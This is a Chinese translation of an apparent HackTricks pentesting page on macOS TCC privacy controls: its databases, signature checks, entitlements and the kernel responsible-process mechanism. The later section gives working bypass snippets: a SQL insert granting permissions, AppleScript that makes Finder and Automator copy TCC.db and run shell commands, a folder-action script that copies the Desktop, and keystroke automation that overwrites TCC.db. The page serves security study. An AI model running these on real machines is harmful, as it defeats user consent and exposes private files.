# macOS TCC

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>**基本信息**

**TCC（透明度、同意与控制）** 是一种专注于管理应用权限的安全协议。其主要作用是保护**定位服务、联系人、照片、麦克风、摄像头、辅助功能和完整磁盘访问权限**等敏感功能。TCC 要求用户在授予应用访问这些内容的权限前明确同意，从而增强隐私保护，并让用户更好地控制自己的数据。

当应用请求访问受保护的功能时，用户会遇到 TCC 提示。用户可通过提示**批准或拒绝访问**。此外，TCC 还支持用户直接执行操作来授予对特定文件的访问权限，例如**将文件拖放到应用中**，确保应用只能访问明确获准的内容。

![TCC 提示示例](https://rainforest.engineering/images/posts/macos-tcc/tcc-prompt.png?1620047855)

**TCC**由位于`/System/Library/PrivateFrameworks/TCC.framework/Support/tccd`的**守护进程**处理，并在`/System/Library/LaunchDaemons/com.apple.tccd.system.plist`中配置（注册 mach 服务`com.apple.tccd.system`）。

每个已登录用户都会运行一个**用户模式的 tccd**，其定义于`/System/Library/LaunchAgents/com.apple.tccd.plist`，并注册 mach 服务`com.apple.tccd`和`com.apple.usernotifications.delegate.com.apple.tccd`。

下面可以看到以系统身份和用户身份运行的 tccd：

```bash
ps -ef | grep tcc
    0   374     1   0 Thu07PM ??         2:01.66 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd system
  501 63079     1   0  6:59PM ??         0:01.95 /System/Library/PrivateFrameworks/TCC.framework/Support/tccd
```

权限会**从父级应用继承**，并根据**Bundle ID**和**Developer ID** **跟踪** **权限**。

### <span class="translation-source-anchor" id="tcc-databases"></span>TCC 数据库

允许或拒绝的记录随后存储在一些 TCC 数据库中：

- 系统范围的数据库位于 **`/Library/Application Support/com.apple.TCC/TCC.db`**。
  - 此数据库受**SIP 保护**，因此只有绕过 SIP 才能写入。
- 用户 TCC 数据库 **`$HOME/Library/Application Support/com.apple.TCC/TCC.db`** 用于存储各用户的偏好设置。
  - 此数据库受到保护，只有具有较高 TCC 权限的进程（例如拥有“完整磁盘访问权限”的进程）才能写入（但它不受 SIP 保护）。

> [!WARNING]
> 前述数据库也受**TCC 保护，无法读取**。因此，除非由具有 TCC 权限的进程读取，否则**你无法读取**常规用户的 TCC 数据库。
>
> 不过请记住，具有这些高级权限的进程（例如拥有**完整磁盘访问权限（FDA）** 或 **`kTCCServiceEndpointSecurityClient`** 权限的进程）能够写入用户的 TCC 数据库。

- 还有一个**第三个** TCC 数据库，位于 **`/var/db/locationd/clients.plist`**，用于指明获准**访问定位服务**的客户端。
- **`/Library/Application Support/com.apple.TCC/REG.db`** 记录已注册的 TCC 数据库路径。植入的用户数据库可能会被拒绝，除非它已注册；仅知道此路径并不能授予对任一数据库的访问权限。<sup>[[6]](#references)</sup>
- **`/Library/Application Support/com.apple.TCC/MDMOverrides.plist`** 包含受管理的隐私偏好策略控制（PPPC）决策。如果某个应用拥有受管理的授权，但普通`access`记录中没有对应条目，请检查此处。<sup>[[7]](#references)</sup>
- 受 SIP 保护的文件 **`/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist`**（但任何人都可读取）是一个允许列表，其中列出了需要 TCC 例外的应用程序。

> [!TIP]
> **iOS** 中的 TCC 数据库位于 **`/private/var/mobile/Library/TCC/TCC.db`**

> [!TIP]
> **通知中心 UI** 可以对系统 TCC 数据库进行**更改**：
>
> ```bash
> codesign -dv --entitlements :- /System/Library/PrivateFrameworks/TCC.framework/> Support/tccd
> [..]
> com.apple.private.tcc.manager
> com.apple.rootless.storage.TCC
> ```
>
> 不过，用户可以使用 **`tccutil`** 命令行实用工具**重置规则**；它没有文档说明的查询操作。<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="query-the-databases"></span>查询数据库

{{#tabs}}
{{#tab name="user DB"}}

```bash
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}

{{#tab name="system DB"}}

```bash
sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db
sqlite> .schema
# Tables: admin, policies, active_policy, access, access_overrides, expired, active_policy_id
# The table access contains the permissions per services
sqlite> select service, client, auth_value, auth_reason from access;
kTCCServiceLiverpool|com.apple.syncdefaultsd|2|4
kTCCServiceSystemPolicyDownloadsFolder|com.tinyspeck.slackmacgap|2|2
kTCCServiceMicrophone|us.zoom.xos|2|2
[...]

# Get all FDA
sqlite> select service, client, auth_value, auth_reason from access where service = "kTCCServiceSystemPolicyAllFiles" and auth_value=2;

# Check user approved permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=2;
# Check user denied permissions for telegram
sqlite> select * from access where client LIKE "%telegram%" and auth_value=0;
```

{{#endtab}}
{{#endtabs}}

> [!TIP]
> 检查这两个数据库，可以查看应用已获准、已禁止或尚未获得的权限（应用会请求该权限）。

- **`service`** 是 TCC **权限**的字符串表示形式
- **`client`** 是具有这些权限的应用的 **Bundle ID** 或**二进制文件路径**
- **`client_type`** 表示它是 Bundle Identifier（0）还是绝对路径（1）

<details>

<summary>如果是绝对路径，该如何执行</summary>

只需执行 **`launctl load you_bin.plist`**，plist 文件示例如下：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <!-- Label for the job -->
    <key>Label</key>
    <string>com.example.yourbinary</string>

    <!-- The path to the executable -->
    <key>Program</key>
    <string>/path/to/binary</string>

    <!-- Arguments to pass to the executable (if any) -->
    <key>ProgramArguments</key>
    <array>
        <string>arg1</string>
        <string>arg2</string>
    </array>

    <!-- Run at load -->
    <key>RunAtLoad</key>
    <true/>

    <!-- Keep the job alive, restart if necessary -->
    <key>KeepAlive</key>
    <true/>

    <!-- Standard output and error paths (optional) -->
    <key>StandardOutPath</key>
    <string>/tmp/YourBinary.stdout</string>
    <key>StandardErrorPath</key>
    <string>/tmp/YourBinary.stderr</string>
</dict>
</plist>
```

</details>

- **`auth_value`** 可以有不同的值：denied（0）、unknown（1）、allowed（2）或 limited（3）。
- **`auth_reason`** 可以取以下值：错误（1）、用户同意（2）、用户设置（3）、系统设置（4）、服务策略（5）、MDM 策略（6）、覆盖策略（7）、缺少用法说明字符串（8）、提示超时（9）、预检未知（10）、已授权（11）、应用类型策略（12）
- **csreq** 字段用于指明如何验证要执行的二进制文件，并授予 TCC 权限：

```bash
# Query to get cserq in printable hex
select service, client, hex(csreq) from access where auth_value=2;

# To decode it (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
BLOB="FADE0C000000003000000001000000060000000200000012636F6D2E6170706C652E5465726D696E616C000000000003"
echo "$BLOB" | xxd -r -p > terminal-csreq.bin
csreq -r- -t < terminal-csreq.bin

# To create a new one (https://stackoverflow.com/questions/52706542/how-to-get-csreq-of-macos-application-on-command-line):
REQ_STR=$(codesign -d -r- /Applications/Utilities/Terminal.app/ 2>&1 | awk -F ' => ' '/designated/{print $2}')
echo "$REQ_STR" | csreq -r- -b /tmp/csreq.bin
REQ_HEX=$(xxd -p /tmp/csreq.bin  | tr -d '\n')
echo "X'$REQ_HEX'"
```

- 如需了解有关表中**其他字段**的更多信息，请[**查看这篇博客文章**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive)。<sup>[[1]](#references)</sup>

你也可以查看应用`System Preferences --> Security & Privacy --> Privacy --> Files and Folders`的**已授予权限**。

> [!TIP]
> 用户可以使用 **`tccutil`** **重置**规则，但若要查询授权情况，必须检查数据库。<sup>[[4]](#references)</sup>

#### <span class="translation-source-anchor" id="reset-tcc-permissions"></span>重置 TCC 权限

```bash
# You can reset all the permissions given to an application with
tccutil reset All app.some.id

# Reset the permissions granted to all apps
tccutil reset All
```

#### <span class="translation-source-anchor" id="identify-apple-events-sender-and-target-grants"></span>识别 Apple 事件的发送方和目标方授权

自动化授权是一个**发送方到目标方**的决策，而不是控制所有应用的权限。如果能够访问用户数据库，请先枚举获准的发送方/目标方配对，再尝试下文的[Apple 事件](macos-apple-events.md)或 Finder 工作流。`csreq`用于识别发送方，`indirect_object_code_identity`用于识别目标方；使用上文的 `csreq` 方法解码任一非空 blob。<sup>[[1]](#references)</sup>

```bash
sqlite3 "$HOME/Library/Application Support/com.apple.TCC/TCC.db" \
  "SELECT client, indirect_object_identifier AS target, \
          hex(csreq) AS sender_req, \
          hex(indirect_object_code_identity) AS target_req \
   FROM access WHERE service='kTCCServiceAppleEvents' AND auth_value=2;"
```

### <span class="translation-source-anchor" id="tcc-signature-checks"></span>TCC 签名检查

TCC **数据库**会存储应用程序的 **Bundle ID**， 但也会**存储**有关**签名**的**信息**，以**确保**请求使用权限的应用确实是正确的应用。

```bash
# From sqlite
sqlite> select service, client, hex(csreq) from access where auth_value=2;
#Get csreq

# From bash
echo FADE0C00000000CC000000010000000600000007000000060000000F0000000E000000000000000A2A864886F763640601090000000000000000000600000006000000060000000F0000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A364E33385657533542580000000000020000001572752E6B656570636F6465722E54656C656772616D000000 | xxd -r -p - > /tmp/telegram_csreq.bin
## Get signature checks
csreq -t -r /tmp/telegram_csreq.bin
(anchor apple generic and certificate leaf[field.1.2.840.113635.100.6.1.9] /* exists */ or anchor apple generic and certificate 1[field.1.2.840.113635.100.6.2.6] /* exists */ and certificate leaf[field.1.2.840.113635.100.6.1.13] /* exists */ and certificate leaf[subject.OU] = "6N38VWS5BX") and identifier "ru.keepcoder.Telegram"
```

> [!WARNING]
> 因此，使用相同名称和捆绑包 ID 的其他应用将无法访问授予其他应用的权限。

### <span class="translation-source-anchor" id="entitlements--tcc-permissions"></span>Entitlements 与 TCC 权限

TCC 授权不会覆盖 **App Sandbox** 限制。沙盒化的相机客户端需要 `com.apple.security.device.camera`；Apple 也为 Hardened Runtime 应用提供此功能。这两种权利都无法绕过单独的用户同意提示。不要将沙盒权利视为所有非沙盒进程的绝对前提。请求失败时，请检查可执行文件的权利以及负责的应用。<sup>[[8]](#references)[[9]](#references)</sup>

请注意，权利以 plist 文件形式存在，是代码签名的一部分，并通过特殊槽位在代码签名中进一步哈希；内核代码或使用 `csops(#169)` 或 `csops_audittoken(#170)` 的用户态代码都可以查询这些权利。

不过，应用要**访问** **某些用户文件夹**，例如 `~/Desktop`、`~/Downloads` 和 `~/Documents`， **不需要**具备任何特定的**权利。** 系统会透明地处理访问，并在需要时**提示用户**。

- [https://newosxbook.com/ent.php](https://newosxbook.com/ent.php)

Apple 的应用**不会生成提示**。它们的**权利**列表中包含**预先授予的权限**，这意味着它们**永远不会弹出窗口**， **也不会**出现在任何 **TCC 数据库**中。例如：

```bash
codesign -dv --entitlements :- /System/Applications/Calendar.app
[...]
<key>com.apple.private.tcc.allow</key>
<array>
    <string>kTCCServiceReminders</string>
    <string>kTCCServiceCalendar</string>
    <string>kTCCServiceAddressBook</string>
</array>
```

这样可以避免 Calendar 要求用户授权访问提醒事项、日历和通讯录。

> [!TIP]
> 除了关于权利的一些官方文档外，还可以找到有关权利的非官方**有趣信息，参见** [**https://newosxbook.com/ent.jl**](https://newosxbook.com/ent.jl)

一些 TCC 权限包括：kTCCServiceAppleEvents、kTCCServiceCalendar、kTCCServicePhotos……没有公开的完整列表，但可以查看这份[**已知项目列表**](https://www.rainforestqa.com/blog/macos-tcc-db-deep-dive#service)。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="sensitive-unprotected-places"></span>未受保护的敏感位置

- $HOME（本身）
- $HOME/.ssh、$HOME/.aws 等
- /tmp

### <span class="translation-source-anchor" id="user-intent--comapplemacl"></span>用户意图 / com.apple.macl

如前所述，可以通过将文件拖放到应用中来**授予应用对该文件的访问权限\&**。此访问权限不会记录在任何 TCC 数据库中，而是作为文件的**扩展** **属性**保存。此属性会**存储获准应用的 UUID**：<sup>[[2]](#references)</sup>

```bash
xattr Desktop/private.txt
com.apple.macl

# Check extra access to the file
## Script from https://gist.githubusercontent.com/brunerd/8bbf9ba66b2a7787e1a6658816f3ad3b/raw/34cabe2751fb487dc7c3de544d1eb4be04701ac5/maclTrack.command
macl_read Desktop/private.txt
Filename,Header,App UUID
"Desktop/private.txt",0300,769FD8F1-90E0-3206-808C-A8947BEBD6C3

# Get the UUID of the app
otool -l /System/Applications/Utilities/Terminal.app/Contents/MacOS/Terminal| grep uuid
    uuid 769FD8F1-90E0-3206-808C-A8947BEBD6C3
```

> [!TIP]
> 有趣的是，**`com.apple.macl`** 属性由 **Sandbox** 而非 tccd 管理。
>
> 另请注意，如果将允许某个应用 UUID 访问的文件从你的电脑移到另一台电脑，由于同一应用在另一台电脑上的 UID 会不同，因此不会授予该应用访问权限。

扩展属性 `com.apple.macl` **无法像其他扩展属性一样清除**，因为它**受 SIP 保护**。不过，正如[**这篇文章中所述**](https://www.brunerd.com/blog/2020/01/07/track-and-tackle-com-apple-macl/)，可以通过**压缩**文件、**删除**文件，然后**解压缩**来停用它。<sup>[[3]](#references)</sup>






## <span class="translation-source-anchor" id="xnu-responsible-process-mechanism"></span>XNU 责任进程机制

在 macOS/iOS 中，**责任进程**机制是一项关键安全功能，供 **TCC（透明度、同意与控制）** 框架及其他安全系统使用，用于追踪最终应对某项操作负责的进程，即使该操作经过了多级子进程。

TCC 检查权限（例如摄像头、麦克风、位置）时，并不总是检查发出请求的直接进程。相反，它会检查**责任进程**——通常是发起该操作的图形界面应用程序，即使实际请求来自辅助进程或守护进程。

要确定实际归因于请求的应用，在触发受保护操作时，持续查看 TCC 的 `AttributionChain` 消息。这比仅仅因为辅助可执行文件调用了 API 就向它授予权限更可靠。将报告的身份与相关 `access` 行中的 Bundle ID 或路径及签名要求进行比较。<sup>[[10]](#references)</sup>

```bash
log stream --debug --predicate 'subsystem == "com.apple.TCC" AND eventMessage BEGINSWITH "AttributionChain"'
```

<details>
<summary>责任进程的设置方式</summary>

### <span class="translation-source-anchor" id="process-structure-fields"></span>进程结构字段

XNU 中的每个进程都维护两个关键的 UUID 标识符：

```c
// From bsd/sys/proc_internal.h
struct proc {
    // ...
    pid_t   p_responsible_pid;          // PID of the responsible process
    uint8_t p_uuid[16];                 // UUID from LC_UUID load command (self)
    uint8_t p_responsible_uuid[16];     // UUID of pid responsible for this process
    // ...
};
```

- **`p_uuid`**：进程自身的 UUID（来自其 Mach-O 二进制文件的 `LC_UUID` 加载命令）
- **`p_responsible_pid`**：责任进程的 PID
- **`p_responsible_uuid`**：责任进程的 UUID（即使该进程退出后仍会保留）

### <span class="translation-source-anchor" id="how-responsible-process-is-set"></span>责任进程的设置方式

1. **进程创建期间（Fork）**

通过 `fork()` 或 `posix_spawn()` 创建新进程时，责任进程会从父进程继承（`exec()` 系统调用会复用现有的 `proc` 结构，因此不会在该处重复此步骤）：

**位置**：`bsd/kern/kern_fork.c:1053`

```c
// In fork1_internal() - called during all process creation
proc_set_responsible_pid(child_proc, parent_proc->p_responsible_pid);
```

**要点：**
- 子进程会**继承**父进程的 `p_responsible_pid`
- 这会在进程层级结构中形成一条**责任链**
- 责任进程通常指向最初的图形界面应用程序

2. **核心函数：`proc_set_responsible_pid()`**

**位置**：`bsd/kern/kern_proc.c:4817-4831`

```c
void
proc_set_responsible_pid(proc_t target_proc, pid_t responsible_pid)
{
    target_proc->p_responsible_pid = responsible_pid;
    
    if (responsible_pid >= 0) {
        proc_t responsible_proc = proc_find(responsible_pid);
        if (responsible_proc != PROC_NULL) {
            // Copy the responsible process's UUID for persistent identification
            proc_getexecutableuuid(responsible_proc, 
                target_proc->p_responsible_uuid, 
                sizeof(target_proc->p_responsible_uuid));
            proc_rele(responsible_proc);
        }
    }
    return;
}
```

**此函数的功能：**
1. 在目标进程中**设置负责进程的 PID**
2. 使用 `proc_find()` **查找负责进程**（增加引用计数）
3. 将负责进程的 `p_uuid` **复制**到目标进程的 `p_responsible_uuid`
4. 使用 `proc_rele()` **释放引用**（减少引用计数）

3. **为什么同时存储 PID 和 UUID？**

这种双重存储方式解决了一个关键问题：

| 字段 | 用途 | 问题 | 解决方案 |
|-------|---------|---------|----------|
| `p_responsible_pid` | 快速查找当前进程 | 进程退出后，PID 可能会被重新使用 | 用于查找活动进程 |
| `p_responsible_uuid` | 持久标识 | 进程终止后仍然有效 | 用于安全检查和审计 |

**问题**：如果负责进程先于子进程退出，PID 可能会被回收并分配给完全不同的进程。

**解决方案**：UUID 不可变，能够唯一标识负责该进程的特定二进制文件，即使该进程已经退出。

### <span class="translation-source-anchor" id="process-creation-flow"></span>进程创建流程

```
┌─────────────────────────────────────────────────────────────┐
│ Parent Process (e.g., Safari)                               │
│ p_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81              │
│ p_responsible_pid: 1234 (points to itself)                 │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
└─────────────────────┬───────────────────────────────────────┘
                      │
                      │ fork() / posix_spawn()
                      ▼
         ┌────────────────────────────┐
         │ kern_fork.c:fork1_internal │
         │                            │
         │ proc_set_responsible_pid(  │
         │   child_proc,              │
         │   parent->p_responsible_pid│
         │ );                         │
         └────────────┬───────────────┘
                      │
                      ▼
         ┌────────────────────────────┐
         │ proc_set_responsible_pid() │
         │                            │
         │ 1. Set p_responsible_pid   │
         │ 2. Find responsible proc   │
         │ 3. Copy UUID               │
         │ 4. Release reference       │
         └────────────┬───────────────┘
                      │
                      ▼
┌─────────────────────────────────────────────────────────────┐
│ Child Process (e.g., SafariHelper)                          │
│ p_uuid: B266C9DD-8E3F-4AAA-9F1E-71D2E3CDEF82              │
│ p_responsible_pid: 1234 (inherited from parent)            │
│ p_responsible_uuid: A155B8BB-7F2C-3EBA-AE7D-60A1F2CDEF81  │
│                     (copied from Safari)                    │
└─────────────────────────────────────────────────────────────┘
```

### <span class="translation-source-anchor" id="uuid-source-lc_uuid-load-command"></span>UUID 来源：LC_UUID 加载命令

存储在 `p_uuid` 中的 UUID 来自 **Mach-O 可执行文件的 `LC_UUID` 加载命令**：

1. **编译时**

```bash
# When linking, the linker (ld) generates a unique UUID
$ ld -o myapp myapp.o
# Embedded in the Mach-O binary as LC_UUID load command
```

2. **执行时间**

**位置**：`bsd/kern/mach_loader.c:2393-2413`

```c
static load_return_t
load_uuid(struct uuid_command *uulp, char *command_end, load_result_t *result)
{
    if ((uulp->cmdsize < sizeof(struct uuid_command)) ||
        (((char *)uulp + sizeof(struct uuid_command)) > command_end)) {
        return LOAD_BADMACHO;
    }

    // Extract UUID from LC_UUID load command
    memcpy(&result->uuid[0], &uulp->uuid[0], sizeof(result->uuid));
    return LOAD_SUCCESS;
}
```

3. **存储在进程结构中**

**位置**：`bsd/kern/kern_exec.c:2281`

```c
// After loading the Mach-O binary during exec()
proc_setexecutableuuid(p, &load_result.uuid[0]);
```

**位置**：`bsd/kern/kern_proc.c:1912-1915`

```c
void
proc_setexecutableuuid(proc_t p, const unsigned char *uuid)
{
    memcpy(p->p_uuid, uuid, sizeof(p->p_uuid));
}
```
</details>


## <span class="translation-source-anchor" id="tcc-privesc--bypasses"></span>TCC 权限提升与绕过

### <span class="translation-source-anchor" id="insert-into-tcc"></span>写入 TCC

如果你在某个时候设法获得了对 TCC 数据库的写入权限，可以使用类似下面的方法添加一条记录（删除注释）：

<details>

<summary>写入 TCC 示例</summary>

```sql
INSERT INTO access (
    service,
    client,
    client_type,
    auth_value,
    auth_reason,
    auth_version,
    csreq,
    policy_id,
    indirect_object_identifier_type,
    indirect_object_identifier,
    indirect_object_code_identity,
    flags,
    last_modified,
    pid,
    pid_version,
    boot_uuid,
    last_reminded
) VALUES (
    'kTCCServiceSystemPolicyDesktopFolder', -- service
    'com.googlecode.iterm2', -- client
    0, -- client_type (0 - bundle id)
    2, -- auth_value  (2 - allowed)
    3, -- auth_reason (3 - "User Set")
    1, -- auth_version (always 1)
    X'FADE0C00000000C40000000100000006000000060000000F0000000200000015636F6D2E676F6F676C65636F64652E697465726D32000000000000070000000E000000000000000A2A864886F7636406010900000000000000000006000000060000000E000000010000000A2A864886F763640602060000000000000000000E000000000000000A2A864886F7636406010D0000000000000000000B000000000000000A7375626A6563742E4F550000000000010000000A483756375859565137440000', -- csreq is a BLOB, set to NULL for now
    NULL, -- policy_id
    NULL, -- indirect_object_identifier_type
    'UNUSED', -- indirect_object_identifier - default value
    NULL, -- indirect_object_code_identity
    0, -- flags
    strftime('%s', 'now'), -- last_modified with default current timestamp
    NULL, -- assuming pid is an integer and optional
    NULL, -- assuming pid_version is an integer and optional
    'UNUSED', -- default value for boot_uuid
    strftime('%s', 'now') -- last_reminded with default current timestamp
);
```

</details>

### <span class="translation-source-anchor" id="tcc-payloads"></span>TCC 利用载荷

如果你设法进入了具有某些 TCC 权限的应用，请查看以下包含可用于滥用这些权限的 TCC 载荷的页面：


{{#ref}}
macos-tcc-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="apple-events"></span>Apple 事件

了解 Apple 事件：


{{#ref}}
macos-apple-events.md
{{#endref}}

### <span class="translation-source-anchor" id="automation-finder-to-fda"></span>通过自动化（Finder）获得 FDA\*

自动化权限在 TCC 中的名称是：**`kTCCServiceAppleEvents`**\
这项特定的 TCC 权限还会指定 TCC 数据库中**可被控制的应用**（因此，该权限并不允许控制所有内容）。

**Finder** 是一个**始终拥有 FDA** 的应用（即使它没有显示在界面中），因此，如果你对它拥有**自动化**权限，就可以滥用它的权限，**让它执行某些操作**。\
在这种情况下，你的应用需要对 **`com.apple.Finder`** 拥有 **`kTCCServiceAppleEvents`** 权限。<sup>[[4]](#references)</sup>

{{#tabs}}
{{#tab name="Steal users TCC.db"}}

```applescript
# This AppleScript will copy the system TCC database into /tmp
osascript<<EOD
tell application "Finder"
    set homeFolder to path to home folder as string
    set sourceFile to (homeFolder & "Library:Application Support:com.apple.TCC:TCC.db") as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}

{{#tab name="Steal systems TCC.db"}}

```applescript
osascript<<EOD
tell application "Finder"
    set sourceFile to POSIX file "/Library/Application Support/com.apple.TCC/TCC.db" as alias
    set targetFolder to POSIX file "/tmp" as alias
    duplicate file sourceFile to targetFolder with replacing
end tell
EOD
```

{{#endtab}}
{{#endtabs}}

据报告，有一种写入变体：当存在通往 Finder 的自动化路径时，让 Finder **重命名用户的 `com.apple.TCC` 目录**。随后，将重命名路径下的数据库复制到暂存目录，在那里修改，再复制回去，并恢复目录名称。新的 `kTCCServiceAppleEvents` 记录必须同时标识**发送方**和 Finder，并包含二者的代码要求；只授权发送方而不指定目标身份，并不等同于此操作。这是一种依赖路径的技术，因此应在目标 macOS 版本上进行验证，而不要想当然地认为仅凭 Finder 自动化就能任意写入数据库。<sup>[[11]](#references)</sup>

> [!WARNING]
> 有了此权限，你就能**要求 Finder 访问受 TCC 限制的文件夹**并把文件交给你，但据我所知，你**无法让 Finder 执行任意代码**，从而充分滥用它的 FDA 访问权限。
>
> 因此，你无法滥用完整的 FDA 功能。

这是获取 Finder 自动化权限时的 TCC 提示：

<figure><img src="../../../../images/image (27).png" alt="" width="244"><figcaption></figcaption></figure>

> [!CAUTION]
> 请注意，由于 **Automator** 应用拥有 TCC 权限 **`kTCCServiceAppleEvents`**，它可以**控制任何应用**，例如 Finder。因此，拥有控制 Automator 的权限后，你也可以通过类似下面的代码控制 **Finder**：

<details>

<summary>在 Automator 中获取一个 shell</summary>

```applescript
osascript<<EOD
set theScript to "touch /tmp/something"

tell application "Automator"
   set actionID to Automator action id "com.apple.RunShellScript"
   tell (make new workflow)
      add actionID to it
      tell last Automator action
         set value of setting "inputMethod" to 1
         set value of setting "COMMAND_STRING" to theScript
      end tell
      execute it
   end tell
   activate
end tell
EOD
# Once inside the shell you can use the previous code to make Finder copy the TCC databases for example and not TCC prompt will appear
```

</details>

**Script Editor 应用**也是如此，它可以控制 Finder，但你无法通过 AppleScript 强制它执行脚本。

### <span class="translation-source-anchor" id="automation-se-to-some-tcc"></span>通过自动化（SE）访问某些 TCC

**System Events 可以创建文件夹操作，而文件夹操作可以访问某些受 TCC 保护的文件夹**（桌面、文稿和下载），因此可以使用如下脚本滥用此行为：

```bash
# Create script to execute with the action
cat > "/tmp/script.js" <<EOD
var app = Application.currentApplication();
app.includeStandardAdditions = true;
app.doShellScript("cp -r $HOME/Desktop /tmp/desktop");
EOD

osacompile -l JavaScript -o "$HOME/Library/Scripts/Folder Action Scripts/script.scpt" "/tmp/script.js"

# Create folder action with System Events in "$HOME/Desktop"
osascript <<EOD
tell application "System Events"
    -- Ensure Folder Actions are enabled
    set folder actions enabled to true

    -- Define the path to the folder and the script
    set homeFolder to path to home folder as text
    set folderPath to homeFolder & "Desktop"
    set scriptPath to homeFolder & "Library:Scripts:Folder Action Scripts:script.scpt"

    -- Create or get the Folder Action for the Desktop
    if not (exists folder action folderPath) then
        make new folder action at end of folder actions with properties {name:folderPath, path:folderPath}
    end if
    set myFolderAction to folder action folderPath

    -- Attach the script to the Folder Action
    if not (exists script scriptPath of myFolderAction) then
        make new script at end of scripts of myFolderAction with properties {name:scriptPath, path:scriptPath}
    end if

    -- Enable the Folder Action and the script
    enable myFolderAction
end tell
EOD

# File operations in the folder should trigger the Folder Action
touch "$HOME/Desktop/file"
rm "$HOME/Desktop/file"
```

### <span class="translation-source-anchor" id="automation-se--accessibility-to-fda"></span>自动化（SE）+ 辅助功能，获取 FDA

对 **`System Events`** 使用自动化权限 + 辅助功能权限（使用 `kTCCServicePostEvent` 和 `kTCCServiceAccessibility`）即可向**进程发送按键**。这样，你就可以滥用 Finder 来修改用户的 TCC.db，或向任意应用授予 FDA（不过可能会要求输入密码）。

Finder 覆写用户 TCC.db 的示例：

```applescript
-- store the TCC.db file to copy in /tmp
osascript <<EOF
tell application "System Events"
    -- Open Finder
    tell application "Finder" to activate

    -- Open the /tmp directory
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke "/tmp"
    delay 1
    keystroke return
    delay 1

    -- Select and copy the file
    keystroke "TCC.db"
    delay 1
    keystroke "c" using {command down}
    delay 1

    -- Resolve $HOME environment variable
    set homePath to system attribute "HOME"

    -- Navigate to the Desktop directory under $HOME
    keystroke "g" using {command down, shift down}
    delay 1
    keystroke homePath & "/Library/Application Support/com.apple.TCC"
    delay 1
    keystroke return
    delay 1

    -- Check if the file exists in the destination and delete if it does (need to send keystorke code: https://macbiblioblog.blogspot.com/2014/12/key-codes-for-function-and-special-keys.html)
    keystroke "TCC.db"
    delay 1
    keystroke return
    delay 1
    key code 51 using {command down}
    delay 1

    -- Paste the file
    keystroke "v" using {command down}
end tell
EOF
```

### <span class="translation-source-anchor" id="ktccserviceaccessibility-to-fda"></span>从 `kTCCServiceAccessibility` 获取 FDA\*

查看此页面，了解一些可用于滥用辅助功能权限、以提升权限至 FDA\* 的[**有效载荷**](macos-tcc-payloads.md#accessibility)，或例如运行键盘记录器。

### <span class="translation-source-anchor" id="endpoint-security-client-to-fda"></span>**Endpoint Security Client 获取 FDA**

如果你拥有 **`kTCCServiceEndpointSecurityClient`**，就拥有 FDA。完。

### <span class="translation-source-anchor" id="system-policy-sysadmin-file-to-fda"></span>System Policy SysAdmin File 获取 FDA

**`kTCCServiceSystemPolicySysAdminFiles`** 允许**更改**用户的 **`NFSHomeDirectory`** 属性，从而更改其主文件夹，因此 可以**绕过 TCC**。<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="user-tcc-db-to-fda"></span>用户 TCC 数据库获取 FDA

获得用户 **TCC** 数据库的**写入权限**后，你**无法**授予自己 **`FDA`** 权限；只有系统数据库中的对应权限才能授予 FDA。

但你**可以**授予自己 **`Automation rights to Finder`**，并滥用前述技术提升权限至 FDA\*。

### <span class="translation-source-anchor" id="fda-to-tcc-permissions"></span>**从 FDA 获取 TCC 权限**

**完全磁盘访问权限**在 TCC 中的名称是 **`kTCCServiceSystemPolicyAllFiles`**

我认为这并不算真正的权限提升，不过以防万一你觉得有用：如果你控制了一个拥有 FDA 的程序，就可以**修改用户的 TCC 数据库并授予自己任何访问权限**。如果你可能会失去 FDA 权限，这可以作为一种持久化手段。

### <span class="translation-source-anchor" id="sip-bypass-to-tcc-bypass"></span>**从 SIP 绕过到 TCC 绕过**

系统的**TCC 数据库**受 **SIP** 保护，因此只有拥有**指定授权的进程才能修改**它。因此，如果攻击者发现针对某个**文件**的 **SIP 绕过**（能够修改受 SIP 限制的文件），就能够：

- **移除** TCC 数据库的保护，并为自己授予所有 TCC 权限。他可以利用以下任一文件，例如：
  - TCC 系统数据库
  - REG.db
  - MDMOverrides.plist

不过，还有另一种利用此 **SIP 绕过来绕过 TCC** 的方法：文件 `/Library/Apple/Library/Bundles/TCC_Compatibility.bundle/Contents/Resources/AllowApplicationsList.plist` 是需要 TCC 例外的应用程序的允许列表。因此，如果攻击者能够**移除此文件的 SIP 保护**，并添加**自己的应用程序**，该应用程序就能绕过 TCC。\
例如，添加终端：

```bash
# Get needed info
codesign -d -r- /System/Applications/Utilities/Terminal.app
```

AllowApplicationsList.plist:

```xml
<?xml version="1.0" encoding="UTF-8"?>
